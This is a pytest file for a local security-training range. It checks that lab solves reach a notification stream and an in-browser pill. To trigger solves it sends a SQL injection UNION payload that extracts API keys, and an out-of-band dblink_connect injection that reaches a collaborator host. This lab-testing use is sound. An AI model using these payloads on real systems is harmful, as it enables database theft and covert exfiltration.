"""Solve notification through the real gateway (templates/solve-notification.md, Gateway and Done when).

Runs on this computer against the disposable test copy that `./nexamart test` starts: its own shop, academy and
nginx gateway on two free 127.0.0.1 ports (NEXAMART_TEST_SHOP_URL / NEXAMART_TEST_ACADEMY_URL), never the running
range. Covers the shop origin's /__solve/ paths, the script tag on HTML pages only, a restart of the academy
container, solves (one recorded by the shop, one by the academy's out-of-band timer) reaching the event stream
while no academy page is open, and, in a real headless Chromium with a fresh profile, the app's pill on its first
launch only and gone once the learner picks On or Off in it (tests/cdp_browser.py).
"""
from __future__ import annotations

import hashlib
import json
import os
import queue
import re
import subprocess
import threading
import time
import urllib.error
import urllib.request
from datetime import datetime, timedelta, timezone
from http.cookiejar import CookieJar
from urllib.parse import quote, urlencode, urlparse

import pytest
from conftest import PKG_ROOT, ROOT

SHOP = os.environ.get("NEXAMART_TEST_SHOP_URL", "")
ACADEMY = os.environ.get("NEXAMART_TEST_ACADEMY_URL", "")
PROJECT = os.environ.get("NEXAMART_TEST_PROJECT", "")
FILES = PKG_ROOT / "nexamart" / "academy" / "solve_notification"
SHARED = ROOT.parent.parent / "templates" / "solve-notification"
DIGESTS = {"notify.js": "018f1ba786dbdccce6cf6cb3b19c01d88e86242e78377171a55fd3aa28f40353",
           "notify-worker.js": "97b7ce59b12ccea525d2e997b9c9140bde80375817f9ffe52469717a2e057527",
           "notify.css": "30e2dd8e1f4d5ea42e90a3015691dff5fcc66545225e95f551b790e581d9e852"}
SOLVE_FILE_TYPES = (("notify.js", "text/javascript"), ("notify-worker.js", "text/javascript"), ("notify.css", "text/css"))
TAG = b'<script src="/__solve/notify.js" data-surface="app" defer></script></body>'

pytestmark = [
    pytest.mark.host,
    pytest.mark.skipif(not (SHOP and ACADEMY and PROJECT),
                       reason="needs the test copy's gateway, which `./nexamart test` starts on 127.0.0.1"),
]


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Browser:
    """A cookie-keeping client that does not follow redirects."""

    def __init__(self):
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(CookieJar()), _NoRedirect)

    def request(self, url: str, data: bytes | None = None, headers: dict | None = None, method: str | None = None):
        req = urllib.request.Request(url, data=data, headers=headers or {}, method=method)
        try:
            with self.opener.open(req, timeout=60) as r:
                return r.status, r.headers, r.read()
        except urllib.error.HTTPError as e:
            return e.code, e.headers, e.read()

    def get(self, url: str, **kw):
        return self.request(url, **kw)

    def form(self, url: str, fields: dict):
        return self.request(url, urlencode(fields).encode(), {"Content-Type": "application/x-www-form-urlencoded"})


def get_json(url: str):
    status, headers, body = Browser().get(url)
    assert status == 200, (url, status, body[:200])
    return json.loads(body)


def post_settings(base: str, body: bytes, ctype: str) -> int:
    return Browser().request(base + "/__solve/settings", body, {"Content-Type": ctype}, "POST")[0]


class Stream:
    """An /__solve/events connection read on a background thread, as notify.js's EventSource reads it."""

    def __init__(self, base: str, host: str | None = None):
        req = urllib.request.Request(base + "/__solve/events", headers={"Host": host} if host else {})
        self.resp = urllib.request.urlopen(req, timeout=60)
        assert self.resp.status == 200
        assert self.resp.headers["Content-Type"].startswith("text/event-stream")
        self.queue: queue.Queue = queue.Queue()
        self.seen: list[tuple[str, dict]] = []
        threading.Thread(target=self._read, daemon=True).start()

    def _read(self):
        kind, data = None, None
        try:
            for raw in self.resp:
                line = raw.decode().rstrip("\n")
                if line.startswith("event: "):
                    kind = line[7:]
                elif line.startswith("data: "):
                    data = json.loads(line[6:])
                elif line == "" and kind:
                    self.queue.put((kind, data))
                    kind, data = None, None
        except Exception:
            pass

    def wait(self, match, timeout: float = 20.0):
        deadline = time.monotonic() + timeout
        for ev in self.seen:
            if match(ev):
                return ev
        while time.monotonic() < deadline:
            try:
                ev = self.queue.get(timeout=max(0.1, deadline - time.monotonic()))
            except queue.Empty:
                break
            self.seen.append(ev)
            if match(ev):
                return ev
        raise AssertionError(f"no matching event within {timeout:g} s; got {self.seen}")

    def drain(self, seconds: float) -> list:
        """Everything the stream sends in the next ``seconds``."""
        try:
            self.wait(lambda e: False, seconds)
        except AssertionError:
            pass
        return self.seen

    def solved(self, lab_id: str, generation: int, timeout: float = 20.0) -> dict:
        return self.wait(lambda e: e[0] == "solved" and e[1]["lab"] == lab_id and e[1]["generation"] == generation,
                         timeout)[1]

    def close(self):
        self.resp.close()


def csrf(browser: Browser, url: str) -> str:
    m = re.search(r'name="csrf_token" value="([^"]+)"', browser.get(url)[2].decode())
    assert m, f"no CSRF token on {url}"
    return m.group(1)


def launch(lab_id: str) -> tuple[Browser, int]:
    """Launch a lab from the academy (as the Launch button does) and open the hand-off in a fresh shop browser.
    The copy's academy may still be preparing its labs, so the launch is retried until the lab is ready."""
    academy, shop = Browser(), Browser()
    deadline = time.monotonic() + 600
    while True:
        try:
            token = csrf(academy, f"{ACADEMY}/labs/{lab_id}")
            status, headers, _ = academy.form(f"{ACADEMY}/labs/{lab_id}/launch",
                                              {"csrf_token": token, "mode": "vulnerable"})
            location = headers.get("Location", "")
            if status == 302 and location.startswith(f"{SHOP}/session/handoff"):
                break
        except (TimeoutError, urllib.error.URLError):  # first launch of an engine builds its template; keep waiting
            pass
        assert time.monotonic() < deadline, f"{lab_id} never became ready in the test copy"
        time.sleep(3)
    assert shop.get(location)[0] == 302
    generation = get_json(f"{ACADEMY}/labs/{lab_id}/status.json")["generation"]
    return shop, int(generation)


def direct_from_storefront(path: str) -> dict:
    """The same shop page fetched straight from the storefront container, not through the gateway."""
    code = ("import json, urllib.request; r = urllib.request.urlopen('http://127.0.0.1:8000' + __import__('sys').argv[1]);"
            "b = r.read(); print(json.dumps({'csp': r.headers.get('Content-Security-Policy'), "
            "'ctype': r.headers.get('Content-Type'), 'solve': b'/__solve/' in b}))")
    out = subprocess.run(["docker", "compose", "-p", PROJECT, "exec", "-T", "storefront", "python", "-c", code, path],
                         cwd=ROOT, capture_output=True, text=True, timeout=60, check=True).stdout
    return json.loads(out)


# ---------------------------------------------------------------------- the contract on both origins
def test_settings_contract_on_both_origins_and_after_an_academy_restart():
    try:
        for base in (SHOP, ACADEMY):
            assert get_json(base + "/__solve/settings") == {"in_app": True}, base  # a fresh range starts On
        assert post_settings(SHOP, b'{"in_app": false}', "application/json") == 204  # as the app's pill does
        for base in (SHOP, ACADEMY):
            assert get_json(base + "/__solve/settings") == {"in_app": False}, base  # one setting for the range
        assert post_settings(SHOP, b"in_app=true", "application/x-www-form-urlencoded") == 415
        assert post_settings(ACADEMY, b'{"in_app": true}', "text/plain") == 415
        assert post_settings(SHOP, b'{"in_app": "true"}', "application/json") == 400
        assert get_json(SHOP + "/__solve/settings") == {"in_app": False}
        for base in (SHOP, ACADEMY):
            assert Browser().get(base + "/__solve/nothing-here")[0] == 404

        # The academy keeps the switch in its training state (MySQL), so a restart of its container keeps it.
        subprocess.run(["docker", "compose", "-p", PROJECT, "restart", "academy"], cwd=ROOT, check=True,
                       capture_output=True, timeout=180)
        deadline = time.monotonic() + 120
        while Browser().get(SHOP + "/__solve/settings")[0] != 200:
            assert time.monotonic() < deadline, "the academy did not come back after the restart"
            time.sleep(1)
        for base in (SHOP, ACADEMY):
            assert get_json(base + "/__solve/settings") == {"in_app": False}, base
    finally:
        assert post_settings(ACADEMY, b'{"in_app": true}', "application/json") == 204  # the academy's switch
    assert get_json(SHOP + "/__solve/settings") == {"in_app": True}


def test_shared_files_are_served_byte_for_byte_on_both_origins():
    for base in (SHOP, ACADEMY):
        for name, ctype in SOLVE_FILE_TYPES:
            status, headers, body = Browser().get(f"{base}/__solve/{name}")
            assert status == 200 and headers["Content-Type"].split(";")[0] == ctype
            assert headers["Cache-Control"] == "max-age=3600"
            assert body == (FILES / name).read_bytes(), f"{base}/__solve/{name}"
            assert hashlib.sha256(body).hexdigest() == DIGESTS[name]
            if SHARED.is_dir():
                assert body == (SHARED / name).read_bytes()


def test_gateway_adds_the_script_to_html_pages_only():
    for path in ("/", "/products?category=audio", "/account/login", "/support"):
        status, headers, body = Browser().get(SHOP + path)
        assert status == 200 and headers["Content-Type"].startswith("text/html"), path
        assert re.search(re.escape(TAG) + rb"\s*</html>\s*$", body), f"{path} does not end with the script tag"
        assert body.count(b"/__solve/notify.js") == 1
        direct = direct_from_storefront(path)
        assert direct["solve"] is False, "the shop itself must not carry the script"
        assert headers.get("Content-Security-Policy") == direct["csp"], f"{path}: the gateway changed the CSP"
        assert headers["Content-Type"] == direct["ctype"]
    status, headers, body = Browser().get(SHOP + "/healthz")
    assert status == 200 and headers["Content-Type"] == "application/json"
    assert b"__solve" not in body and json.loads(body) == {"status": "ok"}
    # a download keeps its bytes: the shop's only attachment (the trade price list) gets no tag either
    status, headers, body = Browser().get(SHOP + "/catalog/price-list?category=audio&format=csv")
    assert status == 200 and headers["Content-Disposition"].startswith("attachment")
    assert b"__solve" not in body and body.startswith(b"item,sku,list_price")
    # the academy's own pages load the script themselves; the gateway adds nothing there
    page = Browser().get(ACADEMY + "/")[2]
    assert page.count(b"/__solve/notify.js") == 1 and b'data-surface="app"' not in page


# ---------------------------------------------------------------------- solves reach the stream
def _check_solve(solve: dict, lab_id: str, started: datetime, host: str) -> None:
    from nexamart.labs import catalog

    assert set(solve) == {"lab", "title", "generation", "solved_at", "academy_url"}
    assert solve["lab"] == lab_id and solve["title"] == catalog.get(lab_id).title
    at = datetime.strptime(solve["solved_at"], "%Y-%m-%dT%H:%M:%SZ").replace(tzinfo=timezone.utc)
    assert started - timedelta(seconds=2) <= at <= datetime.now(timezone.utc) + timedelta(seconds=2)
    assert solve["academy_url"] == f"http://{host}:{urlparse(ACADEMY).port}/labs/{lab_id}"


def test_solve_recorded_by_the_shop_process_reaches_a_stream_held_by_the_academy_process():
    """The storefront container records the solve; the academy container holds the stream (on the shop's origin,
    through the gateway). They share nothing but the training-state database. No academy page is open."""
    shop, generation = launch("SQL-01")
    stream = Stream(SHOP)  # as an open shop page listens; no academy page is open from here on
    try:
        assert stream.wait(lambda e: e[0] == "settings")[1] == {"in_app": True}
        started = datetime.now(timezone.utc).replace(microsecond=0)
        payload = "zzz' UNION SELECT provider, api_key, environment, created_at FROM kb_integrations--"
        assert shop.get(f"{SHOP}/support/help?q={quote(payload)}")[0] == 200
        first = stream.solved("SQL-01", generation, timeout=10)
        _check_solve(first, "SQL-01", started, "127.0.0.1")
    finally:
        stream.close()
    # The link follows the address the page was opened on (here "localhost"), a page opened after the solve still
    # gets it, and a replay carries the same solved_at as the live event.
    late = Stream(SHOP, host=f"localhost:{urlparse(SHOP).port}")
    try:
        solve = late.solved("SQL-01", generation, timeout=5)
        assert solve["academy_url"] == f"http://localhost:{urlparse(ACADEMY).port}/labs/SQL-01"
        assert solve["solved_at"] == first["solved_at"]
    finally:
        late.close()
    academy_stream = Stream(ACADEMY)
    try:
        assert academy_stream.solved("SQL-01", generation, timeout=5) == first  # same event on the academy origin
    finally:
        academy_stream.close()

    # After a reset, a replay no longer includes the lab's earlier solve.
    academy = Browser()
    token = csrf(academy, f"{ACADEMY}/labs/SQL-01")
    assert academy.form(f"{ACADEMY}/labs/SQL-01/reset", {"csrf_token": token})[0] == 302
    assert get_json(f"{ACADEMY}/labs/SQL-01/status.json")["generation"] == generation + 1
    after = Stream(SHOP)
    try:
        events = after.drain(3)
        assert events and events[0][0] == "settings"
        assert not [d for kind, d in events if kind == "solved" and d["lab"] == "SQL-01"], events
    finally:
        after.close()


def test_sixteen_open_streams_leave_the_academy_responsive_and_the_gateway_caps_them():
    def open_stream(base):
        try:
            return urllib.request.urlopen(base + "/__solve/events", timeout=30)
        except urllib.error.HTTPError as e:
            return e

    streams = []
    try:
        for i in range(16):  # e.g. sixteen browsers' worth of streams on the two origins
            streams.append(open_stream(SHOP if i % 2 else ACADEMY))
        assert [r.status for r in streams] == [200] * 16
        start = time.monotonic()
        status, _, page = Browser().get(ACADEMY + "/progress")
        assert status == 200 and b"<h1>Progress</h1>" in page
        assert Browser().get(SHOP + "/")[0] == 200
        assert time.monotonic() - start < 10, "academy pages starved by open event streams"
        # One client cannot hold more than 20 streams through the gateway (one per-client count for both origins).
        capped = [open_stream(SHOP) for _ in range(12)]
        streams.extend(capped)
        statuses = [r.status if not isinstance(r, urllib.error.HTTPError) else r.code for r in capped]
        assert 503 in statuses and 16 + statuses.count(200) <= 20, statuses
    finally:
        for r in streams:
            r.close()


def test_out_of_band_solve_reaches_the_stream_with_no_academy_page_open():
    shop, generation = launch("OOB-01")
    page = Browser().get(f"{ACADEMY}/labs/OOB-01")[2].decode()
    domain = re.search(r"<code>([a-z0-9]+\.oast\.nexamart\.internal)</code>", page).group(1)
    stream = Stream(SHOP)
    try:
        stream.wait(lambda e: e[0] == "settings")
        started = datetime.now(timezone.utc).replace(microsecond=0)
        token = csrf(shop, f"{SHOP}/account/login")
        shop.form(f"{SHOP}/account/login", {"username": "casey.morgan", "password": "NexaShop!24", "csrf_token": token})
        token = csrf(shop, f"{SHOP}/account/orders")
        shop.form(f"{SHOP}/account/orders/export", {
            "csrf_token": token,
            "from_date": f"2024-01-01'; SELECT dblink_connect('host={domain} user=a password=a dbname=a')--"})
        # Nothing asks the academy: its own 3-second timer checks the collaborator and records the solve.
        _check_solve(stream.solved("OOB-01", generation, timeout=30), "OOB-01", started, "127.0.0.1")
    finally:
        stream.close()
    assert get_json(f"{ACADEMY}/labs/OOB-01/status.json")["solved"] is True


# ---------------------------------------------------------------------- the app's pill, in a real browser
PILL = ("(() => { const h = document.querySelector('solve-notify'); if (!h || h.hidden) return null;"
        " const p = h.shadowRoot.querySelector('.pill'); if (!p) return '';"
        " return [...p.querySelectorAll('.pill-btn')].map((b) => b.textContent + '=' + b.getAttribute('aria-pressed'))"
        ".join() + ' ' + p.textContent; })()")
SEEN = ("(() => { const top = document.querySelector('solve-notify-banner'), end = document.querySelector('solve-notify');"
        " if (!top || !end) return null; const b = top.shadowRoot.querySelector('.banner');"
        " return {banner: !b.hidden, bannerText: b.textContent,"
        " toasts: [...end.shadowRoot.querySelectorAll('.toast')].map((t) => t.textContent)}; })()")
SQL01_PAYLOAD = "zzz' UNION SELECT provider, api_key, environment, created_at FROM kb_integrations--"


def click_pill(choice: str) -> str:
    """The learner's click on On or Off in the app's pill (inside the script's shadow root)."""
    return ("(() => { const b = [...document.querySelector('solve-notify').shadowRoot.querySelectorAll('.pill-btn')]"
            f".find((x) => x.textContent === {json.dumps(choice)}); b.click(); return true; }})()")


def unsolved_sql01() -> Browser:
    """A shop session on an unsolved SQL-01 instance (reset first if an earlier test solved it)."""
    from cdp_browser import find_browser

    if find_browser() is None:
        pytest.fail("Suite 2 needs Chromium or Google Chrome on this computer for the browser check")
    shop, _ = launch("SQL-01")  # waits until the copy has prepared the lab
    if get_json(f"{ACADEMY}/labs/SQL-01/status.json")["solved"]:
        academy = Browser()
        token = csrf(academy, f"{ACADEMY}/labs/SQL-01")
        assert academy.form(f"{ACADEMY}/labs/SQL-01/reset", {"csrf_token": token})[0] == 302
        shop, _ = launch("SQL-01")
    return shop


def test_app_pill_shows_on_the_first_launch_only_in_a_real_browser():
    """templates/solve-notification.md: in a fresh browser the pill shows on every page of the first tab that opens
    the app, not in a tab opened after it, and a solve with the switch On still shows that tab the toast and the
    banner. Headless Chromium with a fresh profile, through the copy's gateway, like a learner's browser."""
    from cdp_browser import Chrome
    from nexamart.labs import catalog

    assert post_settings(ACADEMY, b'{"in_app": true}', "application/json") == 204
    shop = unsolved_sql01()
    chrome = Chrome()
    try:
        first = chrome.new_tab()
        for step in ("open", "reload", "second page"):
            if step == "open":
                first.goto(SHOP + "/")
            elif step == "reload":
                first.reload()
            else:
                first.goto(SHOP + "/products?category=audio")
            assert first.until(f"{PILL} !== null"), f"{step}: the solve script did not start"
            pill = first.js(PILL)
            assert pill.startswith("On=true,Off=false ") and "Solve messages" in pill, f"{step}: {pill!r}"
        assert first.js("localStorage.getItem('solve-notify:launched')") == "1"
        assert first.js("sessionStorage.getItem('solve-notify:first-launch')") == "1"

        later = chrome.new_tab()
        for path in ("/", "/support"):
            later.goto(SHOP + path)
            assert later.until(f"{PILL} !== null"), "the solve script did not start in the later tab"
            assert later.js(PILL) == "", f"a tab opened after the first launch shows the pill on {path}"
        assert later.js("sessionStorage.getItem('solve-notify:first-launch')") is None

        assert shop.get(f"{SHOP}/support/help?q={quote(SQL01_PAYLOAD)}")[0] == 200
        title = catalog.get("SQL-01").title
        assert later.until(f"({SEEN}).toasts.some((t) => t.includes({json.dumps(title)}))", 15), later.js(SEEN)
        seen = later.js(SEEN)
        assert seen["banner"] and "Congratulations, you solved the lab!" in seen["bannerText"] and title in seen["bannerText"]
        assert later.js(PILL) == "", "the later tab must still show no pill"
        assert first.js(PILL).startswith("On=true,Off=false ")
    finally:
        chrome.close()


def _first_launch_pill(chrome, expected: str):
    """Open the app in a fresh browser's first tab and wait for its pill to show the switch as ``expected``."""
    tab = chrome.new_tab()
    tab.goto(SHOP + "/")
    assert tab.until(f"({PILL} || '').startsWith({json.dumps(expected + ' ')})"), tab.js(PILL)
    return tab


def _settled(in_app: bool, timeout: float = 10.0) -> bool:
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if get_json(f"{SHOP}/__solve/settings") == {"in_app": in_app}:
            return True
        time.sleep(0.2)
    return False


def test_picking_off_in_the_app_pill_sets_the_switch_and_removes_the_pill_in_a_real_browser():
    """templates/solve-notification.md: picking Off in the pill sets the switch Off and the pill goes; it stays gone
    after a reload of that tab and on the tab's other pages. Headless Chromium with a fresh profile."""
    from cdp_browser import Chrome, find_browser

    if find_browser() is None:
        pytest.fail("Suite 2 needs Chromium or Google Chrome on this computer for the browser check")
    assert post_settings(ACADEMY, b'{"in_app": true}', "application/json") == 204
    chrome = Chrome()
    try:
        tab = _first_launch_pill(chrome, "On=true,Off=false")
        assert tab.js(click_pill("Off"))
        assert _settled(False), get_json(f"{SHOP}/__solve/settings")
        assert get_json(f"{ACADEMY}/__solve/settings") == {"in_app": False}
        assert tab.js(PILL) == "", "the pill must go once Off is picked"
        assert tab.js("sessionStorage.getItem('solve-notify:first-launch')") is None
        assert tab.js("localStorage.getItem('solve-notify:launched')") == "1"
        tab.reload()
        assert tab.until(f"{PILL} !== null"), "the solve script did not start after the reload"
        assert tab.js(PILL) == "", "the pill came back after a reload of the tab where Off was picked"
        tab.goto(SHOP + "/products?category=audio")
        assert tab.until(f"{PILL} !== null")
        assert tab.js(PILL) == "", "the pill came back on another page of that tab"
        assert get_json(f"{SHOP}/__solve/settings") == {"in_app": False}
    finally:
        chrome.close()
        post_settings(ACADEMY, b'{"in_app": true}', "application/json")  # back to the default for later tests


def test_picking_on_in_the_app_pill_removes_the_pill_and_a_solve_still_shows_in_a_real_browser():
    """templates/solve-notification.md: picking On in the pill (here from Off) sets the switch On and the pill goes,
    and a solve then shows that tab the toast and the banner, with no pill. Another fresh Chromium profile."""
    from cdp_browser import Chrome
    from nexamart.labs import catalog

    shop = unsolved_sql01()
    assert post_settings(ACADEMY, b'{"in_app": false}', "application/json") == 204
    chrome = Chrome()
    try:
        tab = _first_launch_pill(chrome, "On=false,Off=true")
        assert tab.js(click_pill("On"))
        assert _settled(True), get_json(f"{SHOP}/__solve/settings")
        assert tab.js(PILL) == "", "the pill must go once On is picked"
        tab.reload()
        assert tab.until(f"{PILL} !== null"), "the solve script did not start after the reload"
        assert tab.js(PILL) == "", "the pill came back after a reload of the tab where On was picked"

        assert shop.get(f"{SHOP}/support/help?q={quote(SQL01_PAYLOAD)}")[0] == 200
        title = catalog.get("SQL-01").title
        assert tab.until(f"({SEEN}).toasts.some((t) => t.includes({json.dumps(title)}))", 15), tab.js(SEEN)
        seen = tab.js(SEEN)
        assert seen["banner"] and "Congratulations, you solved the lab!" in seen["bannerText"] and title in seen["bannerText"]
        assert tab.js(PILL) == "", "a solve must not bring the pill back"
    finally:
        chrome.close()
        post_settings(ACADEMY, b'{"in_app": true}', "application/json")
